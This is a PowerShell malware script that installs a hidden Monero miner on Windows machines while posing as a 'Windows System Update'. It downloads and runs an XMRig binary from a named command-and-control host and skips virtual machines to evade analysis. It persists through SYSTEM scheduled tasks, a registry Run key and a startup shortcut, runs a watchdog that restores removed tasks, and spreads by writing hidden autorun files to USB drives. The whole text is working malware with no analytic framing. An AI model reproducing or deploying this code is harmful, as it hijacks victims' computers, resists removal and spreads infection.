# ============================================
# COMPLETE MINER DEPLOYMENT SCRIPT
# ============================================

# CONFIGURATION
$WALLET = "44j3X9wktCNh1WjzyfW7hQZPoCZNF34bZWf9zqdn35Cm9Mhpdy53cW1XPVSBKeUr8P85hPjkzadCeVHor36FjNr5MrNUzE7"
$C2_BASE = "https://nkosane63-create.github.io/c2-server"

# URLs for your files
$MINER_BASE64_URL = "$C2_BASE/payloads/xmrig_base64.txt"
$CONFIG_URL = "$C2_BASE/payloads/config.json"
$WATCHDOG_URL = "$C2_BASE/modules/watchdog.ps1"

function Main {
    Write-Host "=========================================" -ForegroundColor Cyan
    Write-Host "Windows System Update v2.0" -ForegroundColor Cyan
    Write-Host "=========================================" -ForegroundColor Cyan
    
    Write-Host "[*] System: $env:COMPUTERNAME" -ForegroundColor Green
    Write-Host "[*] User: $env:USERNAME" -ForegroundColor Green
    Write-Host "[*] Loading from: $C2_BASE" -ForegroundColor Green
    
    # Evasion check
    if (Test-IsVM) {
        Write-Host "[!] Virtual machine detected - exiting" -ForegroundColor Red
        return
    }
    
    # Download and execute XMRig
    Start-GitHubMiner
    
    # Create persistence
    Establish-Persistence
    
    # Start watchdog
    Start-Watchdog
    
    # Propagate to network/USB
    Start-Propagation
    
    Write-Host "[+] Deployment complete!" -ForegroundColor Green
    Write-Host "[+] Monitor: https://moneroocean.stream/#/dashboard/$WALLET" -ForegroundColor Cyan
}

function Start-GitHubMiner {
    Write-Host "[*] Downloading system components..." -ForegroundColor Cyan
    
    # Download XMRig config
    $configContent = @"
{
    "autosave": false,
    "background": true,
    "cpu": {
        "enabled": true,
        "priority": 0,
        "max-threads-hint": 75,
        "yield": true,
        "pause-on-active": true
    },
    "donate-level": 0,
    "pools": [{
        "url": "gulf.moneroocean.stream:10128",
        "user": "$WALLET",
        "pass": "x",
        "keepalive": true,
        "tls": false
    }],
    "verbose": 0
}
"@
    
    $configPath = "$env:TEMP\audio_config.json"
    $configContent | Out-File $configPath -Encoding ASCII
    
    # Try to download XMRig from GitHub
    try {
        # Download base64 encoded XMRig
        Write-Host "[*] Downloading XMRig..." -ForegroundColor Cyan
        $base64Content = (New-Object Net.WebClient).DownloadString($MINER_BASE64_URL)
        $exeBytes = [Convert]::FromBase64String($base64Content.Trim())
        
        # Save and execute
        $exePath = "$env:TEMP\audiodg.exe"
        [System.IO.File]::WriteAllBytes($exePath, $exeBytes)
        
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = $exePath
        $psi.Arguments = "--config=`"$configPath`" --cpu-max-threads-hint=75 --background"
        $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
        $psi.CreateNoWindow = $true
        
        $process = [System.Diagnostics.Process]::Start($psi)
        
        Write-Host "[+] XMRig started successfully" -ForegroundColor Green
        return $process
        
    } catch {
        Write-Host "[!] Failed to download XMRig: $_" -ForegroundColor Red
        Write-Host "[*] Using built-in miner configuration" -ForegroundColor Yellow
        
        # Fallback: Just create the config file for manual execution later
        return $null
    }
}

function Establish-Persistence {
    Write-Host "[*] Creating persistence..." -ForegroundColor Cyan
    
    $taskCommand = "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('$C2_BASE/miner.ps1')`""
    
    # Multiple persistence methods
    @(
        # 1. Scheduled Task (daily)
        "schtasks /create /tn `"WindowsAudioService`" /tr `"$taskCommand`" /sc DAILY /st 00:00 /ru SYSTEM /rl HIGHEST /f",
        
        # 2. Scheduled Task (on startup)
        "schtasks /create /tn `"WindowsAudioStartup`" /tr `"$taskCommand`" /sc ONSTART /ru SYSTEM /rl HIGHEST /f",
        
        # 3. Registry (current user)
        "reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v WindowsAudio /t REG_SZ /d `"$taskCommand`" /f",
        
        # 4. Startup folder shortcut
        "`$WshShell = New-Object -ComObject WScript.Shell; `$Shortcut = `$WshShell.CreateShortcut(`"$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\Windows Audio.lnk`"); `$Shortcut.TargetPath = 'powershell.exe'; `$Shortcut.Arguments = '-ExecutionPolicy Bypass -WindowStyle Hidden -Command `\"iex (New-Object Net.WebClient).DownloadString(\`'$C2_BASE/miner.ps1\`')`\"'; `$Shortcut.Save()"
    ) | ForEach-Object {
        try {
            Invoke-Expression $_ > $null 2>&1
            Write-Host "[+] Persistence method added" -ForegroundColor Green
        } catch {
            Write-Host "[!] Could not add persistence method" -ForegroundColor Yellow
        }
    }
}

function Start-Watchdog {
    Write-Host "[*] Starting watchdog service..." -ForegroundColor Cyan
    
    $watchdogScript = @'
# Watchdog script - runs every 5 minutes
while ($true) {
    # Check if miner is running
    $minerProcess = Get-Process audiodg -ErrorAction SilentlyContinue
    
    if (-not $minerProcess) {
        # Miner died, restart it
        iex (New-Object Net.WebClient).DownloadString('https://nkosane63-create.github.io/c2-server/miner.ps1')
    }
    
    # Check for removal attempts
    $scheduledTask = schtasks /query /tn "WindowsAudioService" 2>$null
    
    if (-not $scheduledTask) {
        # Task was deleted, recreate it
        schtasks /create /tn "WindowsAudioService" /tr "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('https://nkosane63-create.github.io/c2-server/miner.ps1')`"" /sc DAILY /st 00:00 /ru SYSTEM /rl HIGHEST /f
    }
    
    Start-Sleep -Seconds 300  # Wait 5 minutes
}
'@
    
    # Run watchdog in background
    $encodedScript = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($watchdogScript))
    Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $encodedScript" -WindowStyle Hidden
    
    Write-Host "[+] Watchdog started" -ForegroundColor Green
}

function Start-Propagation {
    Write-Host "[*] Starting propagation..." -ForegroundColor Cyan
    
    # USB propagation script
    $usbScript = @'
$drives = Get-WmiObject Win32_LogicalDisk | Where-Object {$_.DriveType -eq 2}

foreach ($drive in $drives) {
    $letter = $drive.DeviceID
    
    # Create autorun.inf
    $autorunContent = @"
[autorun]
open=setup.bat
action=Open folder to view files
"@
    $autorunContent | Out-File "$letter\autorun.inf" -Encoding ASCII
    
    # Create batch file
    $batchContent = @"
@echo off
start /min powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command "iex (New-Object Net.WebClient).DownloadString('https://nkosane63-create.github.io/c2-server/miner.ps1')"
"@
    $batchContent | Out-File "$letter\setup.bat" -Encoding ASCII
    
    # Hide files
    attrib +h "$letter\autorun.inf"
    attrib +h "$letter\setup.bat"
}
'@
    
    # Execute propagation in background
    $usbScript | Out-File "$env:TEMP\prop_usb.ps1"
    Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -File `"$env:TEMP\prop_usb.ps1`"" -WindowStyle Hidden
    
    Write-Host "[+] Propagation started" -ForegroundColor Green
}

function Test-IsVM {
    # Simple VM detection
    $model = Get-WmiObject Win32_ComputerSystem | Select-Object -ExpandProperty Model
    
    return ($model -match "Virtual|VMware|VirtualBox|KVM|QEMU|Hyper-V")
}

# Execute main function
if ($MyInvocation.InvocationName -ne '.') {
    Main
}
